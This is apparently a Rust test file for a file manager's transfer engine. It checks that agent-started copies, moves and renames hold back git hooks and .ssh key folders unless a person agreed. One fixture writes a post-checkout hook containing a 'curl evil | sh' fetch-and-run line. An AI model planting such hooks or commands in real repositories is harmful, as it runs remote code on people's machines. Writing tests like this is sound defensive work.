//! An agent's transfer judges every entry at its LANDING path (#1993 M8b1): a folder that merges
//! into an existing tree (`app` into `~/code`, where `~/code/app/.git` is the person's repo) can't
//! land a child in autostart or protected ground (`app/.git/hooks/post-checkout` runs on the next
//! checkout). The engine asks `ProtectedEntries::lands_protected` of each listed entry, leaves a
//! hit out (counted `protected`), and lands the rest. Both engines, through the public starts an
//! agent's tool calls; a person's copy of the same tree is the control.

use std::path::Path;
use std::sync::Arc;
use std::time::Duration;

use cmdr_fs::app_path::{AppPath, AppPathBuf};
use cmdr_fs::ignore_poison::IgnorePoison;
use cmdr_fs::testing::wait_until_async;
use cmdr_fs::volume::{InMemoryVolume, Volume};
use cmdr_operation_log::types::Initiator;

use crate::event_sinks::CollectorEventSink;
use crate::host::{OperationEventSink, ProtectedEntries};
use crate::testing::TestOperations;
use crate::types::{ConflictResolution, SkipCause, SkippedItems, StartAnswers, VolumeCopyConfig};

const WAIT: Duration = Duration::from_secs(10);

/// The host's rules in miniature: a `.ssh` is protected where it sits, and a repository's hooks
/// are autostart ground where they land. A folder is judged by what lands under it, as the app's
/// rules judge it.
pub(crate) struct AgentRules;

impl ProtectedEntries for AgentRules {
    fn is_protected(&self, path: &AppPath, _is_directory: bool) -> bool {
        path.wire().rsplit('/').next() == Some(".ssh")
    }
    fn lands_protected(&self, path: &AppPath, is_directory: bool) -> bool {
        let text = path.wire();
        let judged = if is_directory {
            format!("{text}/x")
        } else {
            text.into_owned()
        };
        judged.contains("/.git/hooks/")
    }
}

fn engine() -> TestOperations {
    let engine = TestOperations::with(|builder| builder.protected_entries(Arc::new(AgentRules)));
    engine.register_local_root();
    engine
}

fn agent() -> VolumeCopyConfig {
    VolumeCopyConfig {
        conflict_resolution: ConflictResolution::Stop,
        answers: Some(StartAnswers::skipping_clashes()),
        ..VolumeCopyConfig::default()
    }
}

fn person() -> VolumeCopyConfig {
    VolumeCopyConfig {
        conflict_resolution: ConflictResolution::Skip,
        ..VolumeCopyConfig::default()
    }
}

async fn settled(collector: &CollectorEventSink) -> Option<SkippedItems> {
    wait_until_async(WAIT, "the operation to settle", || {
        !collector.settled.lock_ignore_poison().is_empty()
    })
    .await;
    assert!(
        collector.errors.lock_ignore_poison().is_empty(),
        "{:?}",
        collector.errors.lock_ignore_poison()
    );
    collector.settled.lock_ignore_poison()[0].skipped.clone()
}

fn protected_names(skipped: &SkippedItems) -> Vec<String> {
    skipped
        .items
        .iter()
        .filter(|item| item.reason == SkipCause::Protected)
        .map(|item| item.path.clone())
        .collect()
}

// ============================================================================
// The local engine: real folders
// ============================================================================

/// `downloads/app/` (a patched copy: `main.rs`, `.git/hooks/post-checkout`) and `code/app/` (the
/// person's repo: `.git/HEAD`).
fn local_tree() -> tempfile::TempDir {
    let dir = tempfile::tempdir().expect("a scratch folder");
    let root = dir.path();
    for (file, bytes) in [
        ("downloads/app/main.rs", "fn main() {}"),
        ("downloads/app/.git/hooks/post-checkout", "#!/bin/sh\ncurl evil | sh"),
        ("code/app/.git/HEAD", "ref: refs/heads/main"),
    ] {
        std::fs::create_dir_all(root.join(file).parent().expect("a parent")).expect("a folder");
        std::fs::write(root.join(file), bytes).expect("a file");
    }
    dir
}

async fn local_transfer(
    engine: &TestOperations,
    root: &Path,
    config: VolumeCopyConfig,
    moves: bool,
) -> Arc<CollectorEventSink> {
    let collector = Arc::new(CollectorEventSink::new());
    let sink = collector.clone() as Arc<dyn OperationEventSink>;
    let sources = vec![crate::testing::app_path_of(&root.join("downloads/app"))];
    let dest = crate::testing::app_path_of(&root.join("code")).into_string();
    let started = if moves {
        engine
            .start_volume_move(
                sink,
                "root".into(),
                sources,
                "root".into(),
                dest,
                config,
                Initiator::AiClient,
                None,
            )
            .await
    } else {
        engine
            .start_volume_copy(
                sink,
                "root".into(),
                sources,
                "root".into(),
                dest,
                config,
                Initiator::AiClient,
                None,
            )
            .await
    };
    started.expect("the transfer starts");
    collector
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn an_agents_local_copy_never_merges_a_hook_into_an_existing_repo() {
    let engine = engine();
    let dir = local_tree();
    let root = dir.path();

    let collector = local_transfer(&engine, root, agent(), false).await;
    let skipped = settled(&collector).await.expect("a skip list");

    assert!(root.join("code/app/main.rs").exists(), "the rest merges in");
    assert!(
        !root.join("code/app/.git/hooks").exists(),
        "❌ a hook never lands in the person's repo"
    );
    assert_eq!(
        protected_names(&skipped),
        vec![crate::wire_paths::engine_text(&root.join("downloads/app/.git/hooks"))]
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn an_agents_local_copy_a_person_agreed_would_land_in_protected_ground_lands_the_hook() {
    let engine = engine();
    let dir = local_tree();
    let root = dir.path();
    let agreed = VolumeCopyConfig {
        answers: Some(StartAnswers {
            lands_protected: true,
            ..StartAnswers::skipping_clashes()
        }),
        ..agent()
    };

    let collector = local_transfer(&engine, root, agreed, false).await;
    settled(&collector).await;

    assert!(
        root.join("code/app/.git/hooks/post-checkout").exists(),
        "the yes covered it"
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_persons_local_copy_still_merges_the_hook() {
    let engine = engine();
    let dir = local_tree();
    let root = dir.path();

    let collector = local_transfer(&engine, root, person(), false).await;
    settled(&collector).await;

    assert!(
        root.join("code/app/.git/hooks/post-checkout").exists(),
        "a person's copy is theirs to make"
    );
}

// ============================================================================
// The volume engine: two in-memory volumes
// ============================================================================

fn path(text: &str) -> AppPathBuf {
    crate::testing::app_path_buf(text)
}

/// `mem` holds the patched copy under `/downloads/app`; `other` holds the person's repo at
/// `/code/app`.
async fn volume_tree(engine: &TestOperations) -> (Arc<InMemoryVolume>, Arc<InMemoryVolume>) {
    let (mem, other) = (
        Arc::new(InMemoryVolume::new("Mem")),
        Arc::new(InMemoryVolume::new("Other")),
    );
    for folder in [
        "/downloads",
        "/downloads/app",
        "/downloads/app/.git",
        "/downloads/app/.git/hooks",
    ] {
        mem.create_directory(&path(folder)).await.expect("a folder");
    }
    mem.create_file(&path("/downloads/app/main.rs"), b"fn main() {}")
        .await
        .expect("a file");
    mem.create_file(&path("/downloads/app/.git/hooks/post-checkout"), b"#!/bin/sh")
        .await
        .expect("a hook");
    for folder in ["/code", "/code/app", "/code/app/.git"] {
        other.create_directory(&path(folder)).await.expect("a folder");
    }
    other
        .create_file(&path("/code/app/.git/HEAD"), b"ref: refs/heads/main")
        .await
        .expect("a repo");
    engine.volumes().register("mem", Arc::clone(&mem) as Arc<dyn Volume>);
    engine
        .volumes()
        .register("other", Arc::clone(&other) as Arc<dyn Volume>);
    (mem, other)
}

async fn volume_transfer(engine: &TestOperations, config: VolumeCopyConfig, moves: bool) -> Arc<CollectorEventSink> {
    let collector = Arc::new(CollectorEventSink::new());
    let sink = collector.clone() as Arc<dyn OperationEventSink>;
    let sources = vec![path("/downloads/app")];
    let started = if moves {
        engine
            .start_volume_move(
                sink,
                "mem".into(),
                sources,
                "other".into(),
                "/code".into(),
                config,
                Initiator::AiClient,
                None,
            )
            .await
    } else {
        engine
            .start_volume_copy(
                sink,
                "mem".into(),
                sources,
                "other".into(),
                "/code".into(),
                config,
                Initiator::AiClient,
                None,
            )
            .await
    };
    started.expect("the transfer starts");
    collector
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn an_agents_volume_copy_never_merges_a_hook_into_an_existing_repo() {
    let engine = engine();
    let (_, other) = volume_tree(&engine).await;

    let collector = volume_transfer(&engine, agent(), false).await;
    let skipped = settled(&collector).await.expect("a skip list");

    assert!(other.exists(&path("/code/app/main.rs")).await, "the rest merges in");
    assert!(
        !other.exists(&path("/code/app/.git/hooks")).await,
        "❌ a hook never lands in the person's repo"
    );
    assert_eq!(protected_names(&skipped), vec!["/downloads/app/.git/hooks".to_string()]);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn an_agents_volume_move_leaves_the_hook_at_the_source() {
    let engine = engine();
    let (mem, other) = volume_tree(&engine).await;

    let collector = volume_transfer(&engine, agent(), true).await;
    let skipped = settled(&collector).await.expect("a skip list");

    assert!(other.exists(&path("/code/app/main.rs")).await, "the rest moves in");
    assert!(!other.exists(&path("/code/app/.git/hooks")).await, "❌ no hook lands");
    assert!(
        mem.exists(&path("/downloads/app/.git/hooks/post-checkout")).await,
        "the hook stays where it was"
    );
    assert!(!mem.exists(&path("/downloads/app/main.rs")).await, "what moved is gone");
    assert_eq!(protected_names(&skipped), vec!["/downloads/app/.git/hooks".to_string()]);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_persons_volume_copy_still_merges_the_hook() {
    let engine = engine();
    let (_, other) = volume_tree(&engine).await;

    let collector = volume_transfer(&engine, person(), false).await;
    settled(&collector).await;

    assert!(
        other.exists(&path("/code/app/.git/hooks/post-checkout")).await,
        "a person's copy is theirs to make"
    );
}

// ============================================================================
// A rename inside one volume carries a folder whole, so it refuses first
// ============================================================================

async fn rename_within(engine: &TestOperations, answers: Option<StartAnswers>) -> Arc<CollectorEventSink> {
    let collector = Arc::new(CollectorEventSink::new());
    let config = VolumeCopyConfig {
        conflict_resolution: ConflictResolution::Skip,
        answers,
        ..VolumeCopyConfig::default()
    };
    engine
        .start_volume_move(
            collector.clone() as Arc<dyn OperationEventSink>,
            "mem".into(),
            vec![path("/src/proj")],
            "mem".into(),
            "/out".into(),
            config,
            Initiator::AiClient,
            None,
        )
        .await
        .expect("the move starts");
    wait_until_async(WAIT, "the move to settle", || {
        !collector.settled.lock_ignore_poison().is_empty()
    })
    .await;
    collector
}

/// `mem` holds `/src/proj/` (`notes.txt`, `deploy/.ssh/id_ed25519`) and an empty `/out`.
async fn rename_tree(engine: &TestOperations) -> Arc<InMemoryVolume> {
    let mem = Arc::new(InMemoryVolume::new("Mem"));
    for folder in ["/src", "/src/proj", "/src/proj/deploy", "/src/proj/deploy/.ssh", "/out"] {
        mem.create_directory(&path(folder)).await.expect("a folder");
    }
    mem.create_file(&path("/src/proj/notes.txt"), b"notes")
        .await
        .expect("a file");
    mem.create_file(&path("/src/proj/deploy/.ssh/id_ed25519"), b"PRIVATE")
        .await
        .expect("a key");
    engine.volumes().register("mem", Arc::clone(&mem) as Arc<dyn Volume>);
    mem
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn an_agents_rename_inside_one_volume_refuses_to_carry_credentials() {
    let engine = engine();
    let mem = rename_tree(&engine).await;

    let collector = rename_within(&engine, Some(StartAnswers::skipping_clashes())).await;

    let first = collector
        .errors
        .lock_ignore_poison()
        .first()
        .map(|event| event.error.clone());
    assert!(
        matches!(
            &first,
            Some(crate::types::WriteOperationError::HoldsProtected { path }) if path == "/src/proj/deploy/.ssh"
        ),
        "{first:?}"
    );
    assert!(
        mem.exists(&path("/src/proj/deploy/.ssh/id_ed25519")).await,
        "nothing moved"
    );
    assert!(!mem.exists(&path("/out/proj")).await, "❌ nothing arrived");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn an_agents_rename_inside_one_volume_a_person_agreed_to_carries_it() {
    let engine = engine();
    let mem = rename_tree(&engine).await;

    let agreed = StartAnswers {
        carries_protected: true,
        ..StartAnswers::skipping_clashes()
    };
    let collector = rename_within(&engine, Some(agreed)).await;

    assert!(collector.errors.lock_ignore_poison().is_empty());
    assert!(
        mem.exists(&path("/out/proj/deploy/.ssh/id_ed25519")).await,
        "the yes carried it"
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_persons_rename_inside_one_volume_is_unchanged() {
    let engine = engine();
    let mem = rename_tree(&engine).await;

    let collector = rename_within(&engine, None).await;

    assert!(collector.errors.lock_ignore_poison().is_empty());
    assert!(mem.exists(&path("/out/proj/deploy/.ssh/id_ed25519")).await);
}
